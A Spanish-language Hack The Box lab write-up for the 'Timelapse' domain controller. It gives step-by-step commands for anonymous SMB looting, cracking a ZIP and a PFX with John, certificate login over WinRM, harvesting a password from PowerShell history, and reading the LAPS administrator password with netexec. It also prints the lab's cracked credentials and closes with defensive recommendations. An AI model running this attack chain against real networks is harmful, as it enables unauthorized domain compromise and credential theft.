# Timelapse — Hack The Box

**Plataforma:** Hack The Box
**Dificultad:** 🟢 Fácil
**SO:** Windows (Active Directory)
**Autor de la máquina:** No confirmado en las capturas
**Fecha de resolución:** 2026
**Técnicas:** SMB anónimo (`guest`) · ZIP protegido con certificado `.pfx` filtrado · Cracking en cadena (ZIP → PFX) con John · Autenticación por certificado en WinRM · Historial de PowerShell con credencial en claro · BloodHound (`ReadLAPSPassword`) · **LAPS** → Administrator

---

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Acceso inicial](#3-acceso-inicial)
4. [Obtención de shell](#4-obtención-de-shell)
   - [Escalada de privilegios](#escalada-de-privilegios--de-legacyy-a-administrator-vía-laps)
5. [Post-explotación y flags](#5-post-explotación-y-flags)
6. [Lección aprendida y recomendaciones defensivas](#6-lección-aprendida-y-recomendaciones-defensivas)
7. [Glosario de herramientas y comandos](#7-glosario-de-herramientas-y-comandos)
8. [Flujo de ataque](#8-flujo-de-ataque)

---

## 1. Reconocimiento

```bash
ping -c 2 10.129.227.113
```

![](Imagenes/01-ping.png)

🛠️ **`ping -c 2`**: confirma que el host responde y, por el TTL (127), que es Windows.

Escaneo completo de puertos TCP:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.227.113
```

![](Imagenes/02-nmap-allports.png)

🛠️ **Nmap** (`-sS` escaneo SYN, `-Pn` sin descubrimiento de host previo, `-p-` todos los puertos): barrido inicial completo para no perder ningún servicio.

```bash
enum-nmap AllPorts
```

![](Imagenes/03-enum-nmap-herramienta-propia.png)

🛠️ **`enum-nmap`**: script propio que construye automáticamente la lista de puertos (`-p`) para el siguiente escaneo a partir de la salida de Nmap.

> 💡 17 puertos abiertos, incluyendo **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/GC), 464 (kpasswd), 5986 (WinRM sobre SSL)** — un controlador de dominio de Active Directory. El puerto **5986** (en vez del habitual 5985) indica que WinRM solo acepta conexiones **cifradas con TLS**, lo cual será relevante más adelante.

Escaneo de versión y scripts por defecto:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,3268,3269,5986,9389,49667,49673,49674,49695 -oN Ports 10.129.227.113
```

![](Imagenes/04-nmap-version-servicios-dominio-timelapse.png)

```
389/tcp open  ldap  Microsoft Windows Active Directory LDAP (Domain: timelapse.htb, Site: Default-First-Site-Name)
5986/tcp open  ssl/wsmans
ssl-cert: Subject: commonName=dc01.timelapse.htb
```

> 💡 Dominio **`timelapse.htb`**, controlador de dominio **`DC01`**.

Añadimos el dominio al `/etc/hosts`:

![](Imagenes/05-etc-hosts-timelapse.png)

🛠️ Añadir el dominio a `/etc/hosts` es necesario porque Kerberos y buena parte de los servicios de Windows dependen de la resolución de nombres, no solo de la IP.

## 2. Enumeración

```bash
kerbrute userenum --dc 10.129.227.113 --domain timelapse.htb /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

![](Imagenes/06-kerbrute-userenum-guest-administrator.png)

🛠️ **Kerbrute**: enumera usuarios válidos de un dominio abusando de las respuestas de Kerberos a peticiones de pre-autenticación (AS-REQ), sin necesitar ninguna credencial previa.

Solo se confirman `guest` y `administrator` con una wordlist genérica — probamos acceso anónimo por SMB:

```bash
netexec smb 10.129.227.113 -u 'guest' -p '' --shares
```

![](Imagenes/07-netexec-smb-guest-shares.png)

```
[+] timelapse.htb\guest:
Shares READ
```

> 💡 El recurso **`Shares`** admite lectura con la cuenta `guest` (sin contraseña) — acceso anónimo real, no una simple sesión nula.

```bash
smbclient //10.129.227.113/Shares -U guest
cd Dev
get winrm_backup.zip
```

![](Imagenes/08-smbclient-shares-guest-descarga-winrm-backup-zip.png)

🛠️ **`smbclient`**: cliente SMB interactivo tipo FTP. Navegamos al subdirectorio `Dev` y descargamos un backup con nombre sugerente: `winrm_backup.zip`.

## 3. Acceso inicial

El ZIP está protegido con contraseña:

```bash
unzip winrm_backup.zip
```

![](Imagenes/09-unzip-winrm-backup-zip-password-incorrecta.png)

```bash
zip2john winrm_backup.zip > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

![](Imagenes/10-zip2john-hash.png)
![](Imagenes/11-john-zip-password-supremelegacy.png)

```
supremelegacy (winrm_backup.zip/legacyy_dev_auth.pfx)
```

🛠️ **¿Qué es `zip2john` y por qué funciona?** Extrae del ZIP cifrado un "hash" representativo de su contraseña, en un formato que John the Ripper puede crackear offline probando contra un diccionario — mucho más rápido que probar contraseñas directamente contra el propio ZIP.

```bash
unzip winrm_backup.zip
```

![](Imagenes/12-unzip-winrm-backup-correcto-pfx.png)

Dentro hay un fichero **`legacyy_dev_auth.pfx`**:

![](Imagenes/13-busqueda-que-es-pfx.png)

> 💡 **¿Qué es un `.pfx` y por qué funciona?** Es un contenedor cifrado (formato **PKCS#12**) que empaqueta un **certificado digital junto a su clave privada**, protegido por su propia contraseña —distinta de la que protegía el ZIP—. Un certificado de este tipo puede usarse para **autenticarse** en servicios que acepten autenticación por certificado de cliente, como WinRM sobre SSL.

```bash
pfx2john legacyy_dev_auth.pfx > hashpfx
john --wordlist=/usr/share/wordlists/rockyou.txt hashpfx
```

![](Imagenes/14-pfx2john-john-password-thuglegacy.png)

```
thuglegacy (legacyy_dev_auth.pfx)
```

🛠️ **`pfx2john`**: mismo principio que `zip2john`, pero extrae el hash de la contraseña que protege un contenedor PKCS#12, para crackearlo con John.

Con la contraseña del PFX extraemos el certificado y la clave privada por separado:

```bash
openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out key.pem -nodes
openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out cert.pem
```

![](Imagenes/15-openssl-pkcs12-extraer-key-cert.png)

🛠️ **`openssl pkcs12`**: convierte el contenedor `.pfx` a los formatos PEM que la mayoría de herramientas Unix/Linux esperan. `-nocerts` extrae solo la clave privada (`-nodes` la deja sin cifrar), `-nokeys` extrae solo el certificado público.

## 4. Obtención de shell

```bash
evil-winrm -i 10.129.227.113 -c cert.pem -k key.pem -S
```

![](Imagenes/16-evil-winrm-cert-key-login-legacyy.png)

> 💡 **¿Por qué funciona esto?** WinRM, al estar configurado sobre SSL (puerto 5986, el que detectamos en el escaneo inicial), acepta **autenticación por certificado de cliente** (`-c cert.pem -k key.pem`) en lugar de usuario/contraseña. El certificado del fichero `.pfx` lleva embebida la identidad de la cuenta `legacyy`, así que basta con presentarlo (junto a su clave privada) para autenticarse como ese usuario — sin necesitar nunca su contraseña de dominio.

```
cd Desktop
ls
```

![](Imagenes/17-user-txt-legacyy-desktop.png)

`user.txt` (34 bytes) confirmado — primera flag. 🔒 *Contenido de la flag omitido a propósito.*

## Escalada de privilegios — de `legacyy` a Administrator vía LAPS

Revisamos el historial de PowerShell del usuario:

```powershell
(Get-PSReadLineOption).HistorySavePath
cd C:\Users\legacyy\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine
type ConsoleHost_history.txt
```

![](Imagenes/18-consolehost-history-password-svc-deploy.png)

```
$p = ConvertTo-SecureString 'E3R$Q62^12p7PLlC%KWaxuaV' -AsPlainText -Force
$c = New-Object System.Management.Automation.PSCredential ('svc_deploy', $p)
```

> 💡 **¿Qué es `PSReadLine` y por qué filtra credenciales?** `PSReadLine` es el módulo que da a la consola de PowerShell su historial de comandos persistente (como el `.bash_history` de Linux), guardando **cada línea tecleada** en texto plano en `ConsoleHost_history.txt`. Si alguna vez se construyó un objeto `PSCredential` escribiendo la contraseña directamente en la consola (en vez de con `Get-Credential`, que la pide de forma interactiva y no la deja en el historial), esa contraseña queda grabada en disco indefinidamente. Aquí queda expuesta la contraseña de otra cuenta de dominio, `svc_deploy`.

```bash
netexec winrm 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV'
```

![](Imagenes/19-netexec-winrm-svc-deploy-pwn3d.png)

```
WINRM-SSL [+] timelapse.htb\svc_deploy:E3R$Q62^12p7PLlC%KWaxuaV (Pwn3d!)
```

Recolectamos el dominio con BloodHound usando esa credencial:

```bash
bloodhound-python -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' -d timelapse.htb -ns 10.129.227.113 -c All --zip
```

![](Imagenes/20-bloodhound-python-recoleccion.png)

🛠️ **BloodHound** (recolector `bloodhound-python`): mapea las relaciones de Active Directory como un grafo (grupos, ACLs, sesiones, delegaciones) para encontrar visualmente rutas de escalada de privilegios.

Al cargarlo en la interfaz de BloodHound, `svc_deploy` pertenece al grupo **`LAPS_Readers`**, que tiene **`ReadLAPSPassword`** sobre `DC01`:

![](Imagenes/21-bloodhound-svc-deploy-laps-readers-readlapspassword-dc01.png)

> 💡 **¿Qué es LAPS y por qué funciona ReadLAPSPassword?** **LAPS** (Local Administrator Password Solution) es la solución de Microsoft para que cada equipo del dominio tenga una contraseña de administrador **local** distinta y rotada periódicamente, almacenada cifrada (o en claro, en la versión "legacy") en un atributo del propio objeto del equipo en Active Directory (`ms-mcs-admpwd` o similar). El permiso **`ReadLAPSPassword`** concede a un grupo o usuario el derecho de **leer** ese atributo para un equipo concreto. Si `svc_deploy` pertenece a `LAPS_Readers`, y ese grupo tiene ese permiso sobre `DC01`, puede recuperar la contraseña de administrador local de `DC01` directamente consultando LDAP — sin necesitar ningún exploit.

Buscamos el comando exacto para extraer esa contraseña:

![](Imagenes/22-busqueda-hacktricks-laps.png)

```bash
netexec ldap 10.129.227.113 -u 'svc_deploy' -p 'E3R$Q62^12p7PLlC%KWaxuaV' -M laps
```

![](Imagenes/23-netexec-ldap-laps-password-dc01.png)

```
Computer:DC01$ User: Password:4pc7HB354]N35z2h3,s[X-&#
```

🛠️ **NetExec, módulo `-M laps`**: consulta directamente vía LDAP los atributos de LAPS de los equipos del dominio visibles para la cuenta autenticada, y descifra/muestra la contraseña si el usuario tiene permiso de lectura.

```bash
netexec winrm 10.129.227.113 -u 'administrator' -p '4pc7HB354]N35z2h3,s[X-&#'
```

![](Imagenes/24-netexec-winrm-administrator-pwn3d.png)

```
WINRM-SSL [+] timelapse.htb\administrator:4pc7HB354]N35z2h3,s[X-&# (Pwn3d!)
```

> 💡 **¿Por qué la contraseña "local" sirve para el Administrator de dominio?** Un controlador de dominio, a efectos de LAPS, es también "un equipo" con su propia cuenta de administrador local gestionada (`DC01$` → cuenta local). En la práctica, en muchos laboratorios y configuraciones reales esa cuenta local administrativa del DC coincide o tiene los mismos privilegios que la cuenta **Administrator** del dominio completo, por lo que recuperar su contraseña equivale a comprometer todo el dominio.

```bash
evil-winrm -u 'administrator' -p '4pc7HB354]N35z2h3,s[X-&#' -i 10.129.227.113 -S
```

![](Imagenes/25-evil-winrm-administrator-whoami-priv.png)

## 5. Post-explotación y flags

```
cd C:\Users\TRX\Desktop
ls
```

![](Imagenes/26-evil-winrm-trx-desktop-root-txt.png)

`root.txt` (34 bytes) confirmado en el escritorio del perfil `TRX` — compromiso total del dominio acreditado. 🔒 *Contenido de la flag omitido a propósito.*

## 6. Lección aprendida y recomendaciones defensivas

| Vulnerabilidad | Dónde | Impacto |
|----------------|-------|---------|
| Recurso SMB `Shares` legible de forma anónima (`guest`) | Puerto 445 | Filtración de un backup con un certificado de autenticación |
| Certificado cliente (`.pfx`) con contraseñas débiles (ZIP y PFX) crackeables con diccionario | `legacyy_dev_auth.pfx` | Permite autenticarse por certificado como `legacyy` sin conocer su contraseña de dominio |
| Credencial en texto plano en el historial de PowerShell | `ConsoleHost_history.txt` | Filtra la contraseña de la cuenta `svc_deploy` |
| Pertenencia innecesaria al grupo `LAPS_Readers` | `svc_deploy` | Permite leer la contraseña de administrador local gestionada por LAPS de cualquier equipo en su alcance, incluido el propio DC |

- Nunca dejar recursos SMB legibles de forma anónima, ni siquiera "solo lectura"; auditar periódicamente qué comparte cada host sin autenticación.
- No almacenar certificados/backups de autenticación en recursos compartidos accesibles; si es imprescindible, usar contraseñas robustas y no reutilizables por diccionario, tanto en el contenedor externo (ZIP) como en el propio certificado (PFX).
- Limpiar o deshabilitar el historial de PowerShell (`Remove-Item (Get-PSReadLineOption).HistorySavePath` o `Set-PSReadLineOption -HistorySaveStyle SaveNothing`) en cuentas usadas para tareas administrativas con credenciales sensibles, y preferir `Get-Credential` interactivo a construir `PSCredential` con contraseñas escritas en la propia línea de comandos.
- Restringir estrictamente la pertenencia a grupos con `ReadLAPSPassword` a cuentas y equipos que realmente lo necesiten — incluir cuentas de servicio en ese grupo expone en la práctica todas las contraseñas de administrador local gestionadas por LAPS en su alcance.

## 7. Glosario de herramientas y comandos

| Herramienta/Comando | Qué es | Para qué sirvió aquí |
|---|---|---|
| `nmap` | Escáner de puertos y servicios | Descubrir los 17 puertos abiertos, incluido WinRM sobre SSL (5986) |
| `kerbrute` | Enumerador de usuarios vía Kerberos | Confirmar `guest` y `administrator` como cuentas válidas |
| `netexec` (`nxc`) | Sucesor de CrackMapExec | Enumerar shares SMB anónimos, validar credenciales, consultar LAPS vía LDAP |
| `smbclient` | Cliente interactivo de SMB | Descargar `winrm_backup.zip` del recurso `Shares` |
| `zip2john` / `pfx2john` | Extractores de hash para John the Ripper | Convertir la protección por contraseña de un ZIP y de un PFX en un hash crackeable offline |
| John the Ripper | Herramienta de cracking de contraseñas | Crackear la contraseña del ZIP (`supremelegacy`) y la del PFX (`thuglegacy`) con diccionario |
| `openssl pkcs12` | Utilidad de manejo de certificados | Extraer el certificado y la clave privada del `.pfx` en formato PEM |
| `evil-winrm` | Shell interactiva sobre WinRM | Autenticación por certificado como `legacyy`, y por contraseña como `svc_deploy`/Administrator |
| `bloodhound-python` | Recolector de datos de AD para BloodHound | Mapear relaciones de ACLs y descubrir la pertenencia de `svc_deploy` a `LAPS_Readers` |
| LAPS (Local Administrator Password Solution) | Mecanismo de Microsoft para gestionar contraseñas de admin local | Objetivo final de la cadena: su contraseña, leída vía `ReadLAPSPassword`, equivale a Administrator del dominio |

## 8. Flujo de ataque

```mermaid
flowchart TD
    A["Enumerar SMB con sesión\nanónima/guest"] --> B{"¿Hay algún recurso\nlegible sin autenticación?"}
    B -- no --> Z["Buscar otro vector"]
    B -- sí --> C["Descargar y revisar su\ncontenido (backups,\nficheros de desarrollo)"]
    C --> D{"¿Contiene un ZIP o\ncontenedor protegido con\ncontraseña?"}
    D -- no --> Z
    D -- sí --> E["Extraer el hash y\ncrackearlo con John"]
    E --> F{"¿El contenido es a su vez\nun certificado .pfx\ntambién protegido?"}
    F -- sí --> E
    F -- no --> G["Usar la credencial\nobtenida"]
    G --> H["Autenticarse en WinRM\ncon certificado cliente"]
    H --> I["Revisar el historial de\nPowerShell del usuario"]
    I --> J{"¿Contiene una credencial\nde otra cuenta?"}
    J -- no --> Z
    J -- sí --> K["Validar la credencial y\nrecolectar el dominio\ncon BloodHound"]
    K --> L{"¿La cuenta pertenece a un\ngrupo con ReadLAPSPassword?"}
    L -- no --> Z
    L -- sí --> M["Leer la contraseña LAPS\ndel administrador local\nvía LDAP"]
    M --> N{"¿El equipo objetivo\nes el propio DC?"}
    N -- sí --> O["La contraseña local\nequivale a la de\nAdministrator de dominio"]
    O --> P["Compromiso total"]
```

> 💡 **El porqué de cada paso:** esta máquina encadena dos cracks sucesivos (ZIP → PFX) antes de llegar a un acceso real, y luego repite el mismo patrón de "filtración en texto plano" visto en otras máquinas de este repositorio —esta vez en el historial de comandos en vez de un fichero de configuración—. El giro final es específico de entornos con LAPS: cuando el objetivo de la cadena de abuso es el propio controlador de dominio, leer su contraseña de "administrador local" es, en la práctica, leer la contraseña de Administrator del dominio completo — por eso cualquier permiso `ReadLAPSPassword` sobre un DC merece la misma atención que un `DCSync`.

---

*Escrito por [Arabot](https://github.com/Caan31) · Hack The Box · práctica CPTS · 2026*
